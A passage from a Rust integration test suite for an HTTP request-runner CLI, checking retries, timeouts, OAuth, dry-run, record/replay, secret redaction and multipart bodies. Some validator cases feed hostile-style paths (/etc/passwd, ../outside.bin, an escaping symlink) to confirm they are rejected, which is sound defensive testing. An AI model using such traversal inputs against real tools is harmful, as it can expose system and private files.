    assert!(second["error"].as_str().unwrap().contains("tok"), "{doc}");
    assert!(!stdout(&out).contains("intermediate-marker-only"));
    let requests = server.requests();
    assert_eq!(requests.len(), 2, "{requests:?}");
    assert!(
        requests.iter().all(|r| r.target == "/first"),
        "{requests:?}"
    );
}

#[test]
fn retry_records_only_final_response_and_replay_performs_no_retries() {
    let dir = TestDir::new("retry-record-replay");
    let token = "final-capture-token-4a5b";
    let server = ScriptServer::start(vec![
        script_response(
            503,
            r#"{"token":"first-attempt-token","marker":"first-attempt-marker"}"#,
        ),
        script_response(200, format!(r#"{{"token":"{token}","ok":true}}"#)),
    ]);
    let base = server.base();
    dir.write(
        "final.http",
        &format!(
            "# @name final-only\n\
# @timeout 1\n\
# @retry 3 delay=1ms\n\
# @assert status == 200\n\
# @capture tok = jsonpath $.token\n\
GET {base}/final\n"
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "final.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    assert!(!text.contains(token), "{text}");
    assert!(!text.contains("first-attempt-marker"), "{text}");
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    assert_eq!(result["assertions"][0]["passed"], true, "{doc}");
    assert_eq!(
        result["response"]["body"], r#"{"token":"***","ok":true}"#,
        "{doc}"
    );
    assert_eq!(server.requests().len(), 2);

    let fixture_dir = dir.path().join("fixtures");
    let fixtures: Vec<_> = fs::read_dir(&fixture_dir)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(fixtures.len(), 1, "{fixtures:?}");
    let fixture: Value = serde_json::from_str(&fs::read_to_string(&fixtures[0]).unwrap()).unwrap();
    assert_eq!(fixture["name"], "final-only");
    assert_eq!(fixture["status"], 200);
    let fixture_body = fixture["body"].as_str().unwrap();
    assert_eq!(
        fixture_body,
        r#"{"token":"REDACTED1xxxxxxxxxxxxxxx","ok":true}"#
    );
    assert!(
        !fixture_body.contains("first-attempt-token"),
        "{fixture_body}"
    );
    assert!(
        !fixture_body.contains("first-attempt-marker"),
        "{fixture_body}"
    );

    let out = suzi(
        dir.path(),
        &["run", "final.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(
        server.connection_count(),
        2,
        "replay must not make network requests"
    );
    let replay_text = stdout(&out);
    assert!(!replay_text.contains(token), "{replay_text}");
    assert!(
        !replay_text.contains("first-attempt-marker"),
        "{replay_text}"
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(doc["results"][0]["assertions"][0]["passed"], true, "{doc}");
    assert_eq!(
        doc["results"][0]["response"]["body"], r#"{"token":"***","ok":true}"#,
        "{doc}"
    );
}

#[test]
fn retry_delay_and_backoff_are_applied() {
    let dir = TestDir::new("retry-backoff");
    let server = ScriptServer::start(vec![
        script_response(503, r#"{"attempt":1}"#),
        script_response(503, r#"{"attempt":2}"#),
        script_response(200, r#"{"attempt":3}"#),
    ]);
    let base = server.base();
    dir.write(
        "backoff.http",
        &format!(
            "# @name backoff\n\
# @retry 3 delay=25ms backoff=3\n\
# @assert status == 200\n\
GET {base}/backoff\n"
        ),
    );
    let started = Instant::now();
    let out = suzi(dir.path(), &["run", "backoff.http", "--json"]);
    let elapsed = started.elapsed();
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    let duration = result["duration_ms"].as_u64().unwrap();
    // Delays before attempts 2 and 3 are 25ms and 25ms*3 = 75ms (total 100ms).
    // Use a generous lower bound so unable-to-apply-backoff (50ms) is still caught.
    assert!(
        duration >= 75,
        "expected backoff delays (>=75ms), got duration_ms={duration}, elapsed={elapsed:?}"
    );
    assert!(elapsed >= Duration::from_millis(75), "elapsed={elapsed:?}");
    assert_eq!(server.requests().len(), 3);
}

#[test]
fn retry_after_seconds_overrides_backoff() {
    let dir = TestDir::new("retry-after-seconds");
    let server = ScriptServer::start(vec![
        script_response_with_headers(503, r#"{"attempt":1}"#, &[("Retry-After", "1")]),
        script_response(200, r#"{"attempt":2}"#),
    ]);
    let base = server.base();
    dir.write(
        "retry-after.http",
        &format!(
            "# @name retry-after\n\
# @retry 2 delay=1ms\n\
# @assert status == 200\n\
GET {base}/retry-after\n"
        ),
    );
    let started = Instant::now();
    let out = suzi(dir.path(), &["run", "retry-after.http", "--json"]);
    let elapsed = started.elapsed();
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    let duration = result["duration_ms"].as_u64().unwrap();
    assert!(
        duration >= 900 && elapsed >= Duration::from_millis(900),
        "expected Retry-After delay, duration_ms={duration}, elapsed={elapsed:?}"
    );
    assert_eq!(server.requests().len(), 2);
}

#[test]
fn retry_after_invalid_value_falls_back_to_backoff() {
    let dir = TestDir::new("retry-after-invalid");
    let server = ScriptServer::start(vec![
        script_response_with_headers(429, r#"{"attempt":1}"#, &[("Retry-After", "not-a-date")]),
        script_response(200, r#"{"attempt":2}"#),
    ]);
    let base = server.base();
    dir.write(
        "retry-after.http",
        &format!(
            "# @name retry-after\n\
# @retry 2 delay=50ms\n\
# @assert status == 200\n\
GET {base}/retry-after\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "retry-after.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    let duration = result["duration_ms"].as_u64().unwrap();
    assert!(
        duration >= 40,
        "expected backoff fallback, duration_ms={duration}"
    );
    assert_eq!(server.requests().len(), 2);
}

#[test]
fn dry_run_retry_and_timeout_make_no_requests() {
    let dir = TestDir::new("retry-dry");
    let server = ScriptServer::start(vec![script_response(500, r#"{"unused":true}"#)]);
    let base = server.base();
    let secret = "dry-retry-secret-6c1d";
    dir.write(
        "dry.http",
        &format!(
            "# @name dry\n\
# @timeout 1\n\
# @retry 3 delay=1ms backoff=2\n\
GET {base}/dry?token={{{{secret:dry_secret}}}}\n\
Authorization: Bearer {{{{secret:dry_secret}}}}\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "dry.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_DRY_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.connection_count(), 0, "dry-run must not connect");
    let text = stdout(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(text.contains("token=***"), "{text}");
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], Value::Null, "{doc}");
    assert!(
        !result.as_object().unwrap().contains_key("response"),
        "{doc}"
    );
    assert_eq!(result["url"], format!("{base}/dry?token=***"), "{doc}");
}

#[test]
fn per_request_timeout_overrides_run_timeout_for_target() {
    let dir = TestDir::new("timeout-target");
    {
        let server = ScriptServer::start(vec![delayed_response(200, r#"{"ok":true}"#, 2000)]);
        let base = server.base();
        dir.write(
            "short.http",
            &format!("# @name short\n# @timeout 1\nGET {base}/slow\n"),
        );
        let out = suzi(
            dir.path(),
            &["run", "short.http", "--timeout", "30", "--json"],
        );
        assert_eq!(
            out.status.code(),
            Some(1),
            "stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let result = &doc["results"][0];
        assert_eq!(result["status"], Value::Null, "{doc}");
        assert!(
            !result.as_object().unwrap().contains_key("response"),
            "{doc}"
        );
        assert!(
            result["error"].as_str().unwrap().contains("request failed"),
            "{doc}"
        );
        assert_eq!(server.requests().len(), 1);
    }
    {
        let server = ScriptServer::start(vec![delayed_response(200, r#"{"ok":true}"#, 2000)]);
        let base = server.base();
        dir.write(
            "long.http",
            &format!("# @name long\n# @timeout 3\nGET {base}/slow\n"),
        );
        let out = suzi(
            dir.path(),
            &["run", "long.http", "--timeout", "1", "--json"],
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        assert_eq!(doc["results"][0]["status"], 200, "{doc}");
        assert_eq!(doc["results"][0]["error"], Value::Null, "{doc}");
        assert_eq!(
            doc["results"][0]["response"]["body"], r#"{"ok":true}"#,
            "{doc}"
        );
        assert_eq!(server.requests().len(), 1);
    }
}

#[test]
fn per_request_timeout_overrides_run_timeout_for_oauth_token_acquisition() {
    let dir = TestDir::new("timeout-oauth");
    let secret = "oauth-timeout-secret-31ac";
    let token = "oauth-timeout-token-77dd";
    let envs = [("SUZI_SECRET_OAUTH_SECRET", secret)];
    {
        let server = ScriptServer::start(vec![delayed_response(
            200,
            format!(r#"{{"access_token":"{token}","token_type":"Bearer"}}"#),
            2000,
        )]);
        let base = server.base();
        dir.write(
            "short.http",
            &format!(
                "# @name short-oauth\n\
# @timeout 1\n\
# @oauth client_credentials {base}/oauth/token client_id=c client_secret={{{{secret:oauth_secret}}}}\n\
GET {base}/protected\n"
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", "short.http", "--timeout", "30", "--json"],
            &envs,
        );
        assert_eq!(
            out.status.code(),
            Some(1),
            "stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let text = stdout(&out);
        assert!(!text.contains(secret), "{text}");
        assert!(!text.contains(token), "{text}");
        let doc = json(&out);
        let result = &doc["results"][0];
        assert_eq!(result["status"], Value::Null, "{doc}");
        assert!(
            !result.as_object().unwrap().contains_key("response"),
            "{doc}"
        );
        assert!(
            result["error"]
                .as_str()
                .unwrap()
                .contains("OAuth token request failed"),
            "{doc}"
        );
        let requests = server.requests();
        assert_eq!(requests.len(), 1, "{requests:?}");
        assert_eq!(requests[0].target, "/oauth/token");
    }
    {
        let server = ScriptServer::start(vec![
            delayed_response(
                200,
                format!(r#"{{"access_token":"{token}","token_type":"Bearer"}}"#),
                2000,
            ),
            script_response(200, format!(r#"{{"ok":true,"token":"{token}"}}"#)),
        ]);
        let base = server.base();
        dir.write(
            "long.http",
            &format!(
                "# @name long-oauth\n\
# @timeout 3\n\
# @oauth client_credentials {base}/oauth/token client_id=c client_secret={{{{secret:oauth_secret}}}}\n\
GET {base}/protected\n"
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", "long.http", "--timeout", "1", "--json"],
            &envs,
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let text = stdout(&out);
        assert!(!text.contains(secret), "{text}");
        assert!(!text.contains(token), "{text}");
        let doc = json(&out);
        let result = &doc["results"][0];
        assert_eq!(result["status"], 200, "{doc}");
        assert_eq!(result["error"], Value::Null, "{doc}");
        assert_eq!(
            result["response"]["body"], r#"{"ok":true,"token":"***"}"#,
            "{doc}"
        );
        let requests = server.requests();
        assert_eq!(requests.len(), 2, "{requests:?}");
        assert_eq!(requests[0].target, "/oauth/token");
        let form = form_pairs(&requests[0].body);
        assert_eq!(form.get("client_secret").map(String::as_str), Some(secret));
        assert_eq!(requests[1].target, "/protected");
        let expected_auth = format!("Bearer {token}");
        assert_eq!(
            requests[1].headers.get("authorization").map(String::as_str),
            Some(expected_auth.as_str())
        );
    }
}

#[test]
fn invalid_retry_and_timeout_directives_exit_2_with_zero_requests() {
    let dir = TestDir::new("invalid-retry-timeout");
    let server = ScriptServer::start(vec![script_response(200, r#"{"ok":true}"#)]);
    let base = server.base();
    let cases = [
        (
            "duplicate-timeout",
            format!("# @timeout 1\n# @timeout 2\nGET {base}/x\n"),
            2,
        ),
        (
            "duplicate-retry",
            format!("# @retry 2\n# @retry 3\nGET {base}/x\n"),
            2,
        ),
        ("attempts-low", format!("# @retry 1\nGET {base}/x\n"), 1),
        ("attempts-high", format!("# @retry 11\nGET {base}/x\n"), 1),
        (
            "bad-delay-unit",
            format!("# @retry 2 delay=2m\nGET {base}/x\n"),
            1,
        ),
        (
            "zero-delay",
            format!("# @retry 2 delay=0ms\nGET {base}/x\n"),
            1,
        ),
        (
            "bad-backoff",
            format!("# @retry 2 backoff=11\nGET {base}/x\n"),
            1,
        ),
        ("zero-timeout", format!("# @timeout 0\nGET {base}/x\n"), 1),
        ("bad-timeout", format!("# @timeout soon\nGET {base}/x\n"), 1),
    ];
    for (name, src, line) in cases {
        dir.write("bad.http", &src);
        let out = suzi(dir.path(), &["run", "bad.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{name}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "{name}: {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains(&format!("bad.http:{line}:")), "{name}: {err}");
    }
    assert_eq!(server.connection_count(), 0);
}

#[test]
fn body_file_sends_raw_binary_bytes_relative_to_request_file() {
    let dir = TestDir::new("body-file-binary");
    let server = TestServer::start();
    let base = server.base();
    let payload: Vec<u8> = b"prefix\x00\xff\xfe\r\nsuffix".to_vec();
    dir.write(
        "nested/request.http",
        &format!("# @name raw-binary\n# @body-file payload.bin\nPOST {base}/raw\n"),
    );
    fs::write(dir.path().join("nested/payload.bin"), &payload).unwrap();

    let out = suzi(dir.path(), &["run", "nested/request.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    assert!(!text.contains("prefix"), "{text}");
    assert!(!text.contains("suffix"), "{text}");
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0}),
        "{doc}"
    );
    let requests = server.requests();
    assert_eq!(requests.len(), 1, "{requests:?}");
    assert_eq!(requests[0].method, "POST");
    assert_eq!(requests[0].target, "/raw");
    assert_eq!(requests[0].body_bytes, payload);
    assert_eq!(
        requests[0].headers.get("content-type").map(String::as_str),
        Some("application/octet-stream")
    );
    assert_eq!(server.request_count(), 1);
}

#[test]
fn multipart_form_sends_fields_files_order_filename_and_boundary() {
    fn parse_parts(body: &[u8], boundary: &str) -> Vec<(String, Vec<u8>)> {
        let prefix = format!("--{boundary}\r\n");
        let closing = format!("--{boundary}--\r\n");
        assert!(
            body.starts_with(prefix.as_bytes()),
            "missing opening boundary: {:?}",
            String::from_utf8_lossy(body)
        );
        assert!(
            body.ends_with(closing.as_bytes()),
            "missing closing boundary: {:?}",
            String::from_utf8_lossy(body)
        );
        let mut rest = &body[prefix.len()..body.len() - closing.len()];
        let separator = format!("\r\n--{boundary}");
        let mut parts = Vec::new();
        loop {
            assert!(rest.len() >= 4, "truncated part");
            let header_end = rest
                .windows(4)
                .position(|window| window == b"\r\n\r\n")
                .expect("part header terminator");
            let headers = String::from_utf8(rest[..header_end].to_vec()).unwrap();
            rest = &rest[header_end + 4..];
            if let Some(content_end) = rest
                .windows(separator.len())
                .position(|window| window == separator.as_bytes())
            {
                parts.push((headers, rest[..content_end].to_vec()));
                rest = &rest[content_end + separator.len()..];
                assert!(rest.starts_with(b"\r\n"), "missing CRLF after boundary");
                rest = &rest[2..];
            } else {
                assert!(rest.ends_with(b"\r\n"), "missing final CRLF");
                parts.push((headers, rest[..rest.len() - 2].to_vec()));
                break;
            }
        }
        parts
    }

    let dir = TestDir::new("multipart-form");
    let server = TestServer::start();
    let base = server.base();
    let secret = "multipart-secret-value-xyz";
    let file_bytes = b"file-bytes\x00\xff\r\nmultipart-file-marker".to_vec();
    let file_path = dir.write("assets/report 2026@final#1.pdf", "");
    fs::write(file_path, &file_bytes).unwrap();
    dir.write(
        "form.http",
        &format!(
            "# @name multipart\n\
# @form-field token={{{{secret:FORM_TOKEN}}}}\n\
# @form-file upload=assets/report 2026@final#1.pdf\n\
# @form-field alpha=one\n\
# @form-field alpha=two\n\
# @form-field note=first=second\n\
# @form-field greeting={{{{GREETING_MISSING_987 ?? hi}}}}\n\
POST {base}/multi\n\
content-type: text/plain\n"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "form.http", "--json"],
        &[("SUZI_SECRET_FORM_TOKEN", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    let err = stderr(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(!err.contains(secret), "{err}");
    assert!(!text.contains("multipart-file-marker"), "{text}");
    assert!(!err.contains("multipart-file-marker"), "{err}");

    let requests = server.requests();
    assert_eq!(requests.len(), 1, "{requests:?}");
    let content_type = requests[0]
        .headers
        .get("content-type")
        .map(String::as_str)
        .expect("content-type header");
    let boundary = content_type
        .strip_prefix("multipart/form-data; boundary=")
        .unwrap_or_else(|| panic!("unexpected content-type: {content_type}"));
    assert!(boundary.starts_with("suzi-"), "{boundary}");
    assert!(!content_type.contains("text/plain"), "{content_type}");
    assert!(!String::from_utf8_lossy(&requests[0].body_bytes).contains("report 2026@final#1.pdf"));

    let parts = parse_parts(&requests[0].body_bytes, boundary);
    let expected = vec![
        (
            r#"Content-Disposition: form-data; name="token""#.to_string(),
            secret.as_bytes().to_vec(),
        ),
        (
            r#"Content-Disposition: form-data; name="upload"; filename="report_2026_final_1.pdf""#
                .to_string(),
            file_bytes.clone(),
        ),
        (
            r#"Content-Disposition: form-data; name="alpha""#.to_string(),
            b"one".to_vec(),
        ),
        (
            r#"Content-Disposition: form-data; name="alpha""#.to_string(),
            b"two".to_vec(),
        ),
        (
            r#"Content-Disposition: form-data; name="note""#.to_string(),
            b"first=second".to_vec(),
        ),
        (
            r#"Content-Disposition: form-data; name="greeting""#.to_string(),
            b"hi".to_vec(),
        ),
    ];
    assert_eq!(parts, expected);
    assert_eq!(server.request_count(), 1);
}

#[test]
fn body_file_errors_fail_before_http_and_zero_requests() {
    let dir = TestDir::new("body-file-errors");
    let server = TestServer::start();
    let base = server.base();
    fs::create_dir_all(dir.path().join("folder")).unwrap();
    let cases = [
        (
            "missing-body.http",
            format!("# @name missing-body\n# @body-file missing.bin\nPOST {base}/x\n"),
            "missing.bin",
        ),
        (
            "directory-body.http",
            format!("# @name directory-body\n# @body-file folder\nPOST {base}/x\n"),
            "folder",
        ),
        (
            "missing-form.http",
            format!(
                "# @name missing-form\n# @form-file upload=missing-upload.bin\nPOST {base}/x\n"
            ),
            "missing-upload.bin",
        ),
        (
            "directory-form.http",
            format!("# @name directory-form\n# @form-file upload=folder\nPOST {base}/x\n"),
            "folder",
        ),
    ];
    for (file, source, path) in cases {
        dir.write(file, &source);
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        assert_eq!(doc["summary"]["failed"], 1, "{file}: {doc}");
        let result = &doc["results"][0];
        assert!(
            result["error"]
                .as_str()
                .is_some_and(|error| error.contains(path)),
            "{file}: {doc}"
        );
        assert!(result.get("response").is_none(), "{file}: {doc}");
    }

    #[cfg(unix)]
    {
        dir.write("outside.bin", "outside-body-secret-marker");
        dir.write(
            "nested/escape.http",
            &format!("# @name symlink-body\n# @body-file link.bin\nPOST {base}/x\n"),
        );
        symlink("../outside.bin", dir.path().join("nested/link.bin")).unwrap();
        let out = suzi(dir.path(), &["run", "nested/escape.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let text = stdout(&out);
        assert!(
            text.contains("link.bin"),
            "stdout {text} stderr {}",
            stderr(&out)
        );
        assert!(!text.contains("outside-body-secret-marker"), "{text}");
        assert!(!stderr(&out).contains("outside-body-secret-marker"));
    }
    assert_eq!(server.request_count(), 0);
}

#[test]
fn invalid_body_and_form_directives_exit_2_with_zero_requests() {
    let dir = TestDir::new("invalid-body-form");
    let server = TestServer::start();
    let base = server.base();
    let cases: Vec<(&str, String, usize, &str)> = vec![
        (
            "duplicate-body-file",
            format!("# @body-file a.bin\n# @body-file b.bin\nPOST {base}/x\n"),
            2,
            "duplicate @body-file directive",
        ),
        (
            "body-file-literal",
            format!("# @body-file a.bin\nPOST {base}/x\n\nhello\n"),
            1,
            "@body-file cannot be combined with a literal request body",
        ),
        (
            "form-literal",
            format!("# @form-field a=b\nPOST {base}/x\n\nhello\n"),
            1,
            "form directives cannot be combined with a literal request body",
        ),
        (
            "body-file-after-form",
            format!("# @form-field a=b\n# @body-file a.bin\nPOST {base}/x\n"),
            2,
            "@body-file cannot be combined with form directives",
        ),
        (
            "form-field-after-body-file",
            format!("# @body-file a.bin\n# @form-field a=b\nPOST {base}/x\n"),
            2,
            "@form-field cannot be combined with @body-file",
        ),
        (
            "form-file-after-body-file",
            format!("# @body-file a.bin\n# @form-file upload=a.bin\nPOST {base}/x\n"),
            2,
            "@form-file cannot be combined with @body-file",
        ),
        (
            "absolute-body-file",
            format!("# @body-file /etc/passwd\nPOST {base}/x\n"),
            1,
            "@body-file path must be relative",
        ),
        (
            "empty-body-file",
            format!("# @body-file\nPOST {base}/x\n"),
            1,
            "malformed @body-file directive: expected a path",
        ),
        (
            "escape-body-file",
            format!("# @body-file ../outside.bin\nPOST {base}/x\n"),
            1,
            "@body-file path escapes the request directory",
        ),
        (
            "absolute-form-file",
            format!("# @form-file upload=/etc/passwd\nPOST {base}/x\n"),
            1,
            "@form-file path must be relative",
        ),
        (
            "empty-form-file",
            format!("# @form-file upload=\nPOST {base}/x\n"),
            1,
            "malformed @form-file directive: expected a path",
        ),
        (
            "escape-form-file",
            format!("# @form-file upload=../outside.bin\nPOST {base}/x\n"),
            1,
            "@form-file path escapes the request directory",
        ),
        (
            "invalid-form-field-name",
            format!("# @form-field bad name=value\nPOST {base}/x\n"),
            1,
            "invalid @form-field name",
        ),
        (
            "empty-form-field-name",
            format!("# @form-field =value\nPOST {base}/x\n"),
            1,
            "invalid @form-field name",
        ),
        (
            "malformed-form-field",
            format!("# @form-field noequals\nPOST {base}/x\n"),
            1,
            "malformed @form-field directive",
        ),
        (
            "invalid-form-file-name",
            format!("# @form-file bad name=file.bin\nPOST {base}/x\n"),
            1,
            "invalid @form-file name",
        ),
        (
            "malformed-form-file",
            format!("# @form-file upload\nPOST {base}/x\n"),
            1,
            "malformed @form-file directive: expected `name=path`",
        ),
    ];
    for (name, source, line, fragment) in cases {
        dir.write("bad.http", &source);
        let out = suzi(dir.path(), &["run", "bad.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{name}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "{name}: {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains(&format!("bad.http:{line}:")), "{name}: {err}");
        assert!(err.contains(fragment), "{name}: {err}");
    }
    assert_eq!(server.request_count(), 0);
}

#[test]
fn dry_run_body_and_form_placeholders_and_missing_file() {
    let dir = TestDir::new("dry-run-body-form");
    let server = TestServer::start();
    let base = server.base();
    let secret = "dry-secret-abc-987";
    let payload = b"dry-body-file-marker\x00\xff".to_vec();
    let upload = b"dry-form-file-marker\x00tail".to_vec();
    dir.write("payload.bin", "");
    fs::write(dir.path().join("payload.bin"), &payload).unwrap();
    dir.write("files/upload.bin", "");
    fs::write(dir.path().join("files/upload.bin"), &upload).unwrap();
    dir.write(
        "dry_valid.http",
        &format!(
            "# @name dry-body\n\
# @body-file payload.bin\n\
POST {base}/body\n\
\n\
###\n\
# @name dry-form\n\
# @form-field label=visible\n\
# @form-field token={{{{secret:DRY_TOKEN}}}}\n\
# @form-field fallback={{{{DRY_MISSING_987 ?? fallback-val}}}}\n\
# @form-file upload=files/upload.bin\n\
POST {base}/form\n\
content-type: text/plain\n"
        ),
    );

    let envs = [("SUZI_SECRET_DRY_TOKEN", secret)];
    let out = suzi_with_env(dir.path(), &["run", "dry_valid.http", "--dry-run"], &envs);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    let err = stderr(&out);
    assert!(text.contains("DRY-RUN  dry-body"), "{text}");
    assert!(text.contains("DRY-RUN  dry-form"), "{text}");
    assert!(
        text.contains(&format!("@body-file payload.bin ({} bytes)", payload.len())),
        "{text}"
    );
    assert!(
        text.contains("Content-Type: application/octet-stream"),
        "{text}"
    );
    assert!(text.contains("@form-field label=visible"), "{text}");
    assert!(text.contains("@form-field token=***"), "{text}");
    assert!(text.contains("@form-field fallback=fallback-val"), "{text}");
    assert!(
        text.contains(&format!(
            "@form-file upload=files/upload.bin ({} bytes)",
            upload.len()
        )),
        "{text}"
    );
    assert!(
        text.contains("Content-Type: multipart/form-data; boundary=suzi-"),
        "{text}"
    );
    assert!(!text.contains(secret), "{text}");
    assert!(!err.contains(secret), "{err}");
    assert!(!text.contains("dry-body-file-marker"), "{text}");
    assert!(!text.contains("dry-form-file-marker"), "{text}");

    let out_json = suzi_with_env(
        dir.path(),
        &["run", "dry_valid.http", "--dry-run", "--json"],
        &envs,
    );
    assert_eq!(
        out_json.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out_json),
        stderr(&out_json)
    );
    let json_text = stdout(&out_json);
    let doc = json(&out_json);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0}),
        "{doc}"
    );
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    for result in results {
        assert!(result.get("response").is_none(), "{doc}");
        assert!(result.get("dry_run_request").is_none(), "{doc}");
        assert!(result.get("body").is_none(), "{doc}");
        assert_eq!(result["request"]["truncated"], false, "{doc}");
    }
    assert_eq!(
        results[0]["request"]["body"],
        format!("@body-file payload.bin ({} bytes)", payload.len())
    );
    assert_eq!(
        results[1]["request"]["body"],
        format!(
            "@form-field label=visible\n@form-field token=***\n\
             @form-field fallback=fallback-val\n\
             @form-file upload=files/upload.bin ({} bytes)",
            upload.len()
        )
    );
    assert!(!json_text.contains(secret), "{json_text}");
    assert!(!json_text.contains("dry-body-file-marker"), "{json_text}");
    assert!(!json_text.contains("dry-form-file-marker"), "{json_text}");

    dir.write(
        "dry_missing.http",
        &format!("# @name dry-missing\n# @body-file absent-dry.bin\nPOST {base}/missing\n"),
    );
    let missing = suzi(dir.path(), &["run", "dry_missing.http", "--dry-run"]);
    assert_eq!(
        missing.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&missing),
        stderr(&missing)
    );
    let missing_text = stdout(&missing);
    assert!(missing_text.contains("FAIL  dry-missing"), "{missing_text}");
    assert!(missing_text.contains("absent-dry.bin"), "{missing_text}");

    let missing_json = suzi(
        dir.path(),
        &["run", "dry_missing.http", "--dry-run", "--json"],
    );
    assert_eq!(missing_json.status.code(), Some(1));
    let missing_doc = json(&missing_json);
    let missing_result = &missing_doc["results"][0];
    assert!(
        missing_result["error"]
            .as_str()
            .is_some_and(|error| error.contains("absent-dry.bin")),
        "{missing_doc}"
    );
    assert!(missing_result.get("response").is_none(), "{missing_doc}");
    assert_eq!(server.request_count(), 0);
}

#[cfg(unix)]
#[test]
fn dry_run_body_and_form_files_only_need_metadata() {
    let dir = TestDir::new("dry-run-metadata");
    let server = TestServer::start();
    let base = server.base();
    let body_payload = b"unreadable-body-payload";
    let form_payload = b"unreadable-form-payload";
    dir.write("payload.bin", "");
    fs::write(dir.path().join("payload.bin"), body_payload).unwrap();
    dir.write("upload.bin", "");
    fs::write(dir.path().join("upload.bin"), form_payload).unwrap();
    dir.write(
        "dry.http",
        &format!(
            "# @name dry-body\n\
# @body-file payload.bin\n\
POST {base}/body\n\
\n\
###\n\
# @name dry-form\n\
# @form-file upload=upload.bin\n\
POST {base}/form\n"
        ),
    );
    fs::set_permissions(
        dir.path().join("payload.bin"),
        fs::Permissions::from_mode(0o000),
    )
    .unwrap();
    fs::set_permissions(
        dir.path().join("upload.bin"),
        fs::Permissions::from_mode(0o000),
    )
    .unwrap();

    let out = suzi(dir.path(), &["run", "dry.http", "--dry-run"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    assert!(
        text.contains(&format!(
            "@body-file payload.bin ({} bytes)",
            body_payload.len()
        )),
        "{text}"
    );
    assert!(
        text.contains(&format!(
            "@form-file upload=upload.bin ({} bytes)",
            form_payload.len()
        )),
        "{text}"
    );
    assert_eq!(server.request_count(), 0);
    assert!(!text.contains("unreadable-body-payload"), "{text}");
    assert!(!text.contains("unreadable-form-payload"), "{text}");
    fs::set_permissions(
        dir.path().join("payload.bin"),
        fs::Permissions::from_mode(0o600),
    )
    .unwrap();
    fs::set_permissions(
        dir.path().join("upload.bin"),
        fs::Permissions::from_mode(0o600),
    )
    .unwrap();
}

#[test]
fn replay_skips_body_file_reads_but_redacts_resolved_form_secrets() {
    let dir = TestDir::new("replay-body-form");
    let server = TestServer::start();
    let base = server.base();
    let secret = "replay-secret-value-abc123";
    let envs = [("SUZI_SECRET_REPLAY_TOKEN", secret)];
    let payload = b"replay-body-file-marker\x00bytes".to_vec();
    let asset = b"replay-form-file-marker\x00\xff".to_vec();
    dir.write("payload.bin", "");
    fs::write(dir.path().join("payload.bin"), &payload).unwrap();
    dir.write("asset.bin", "");
    fs::write(dir.path().join("asset.bin"), &asset).unwrap();
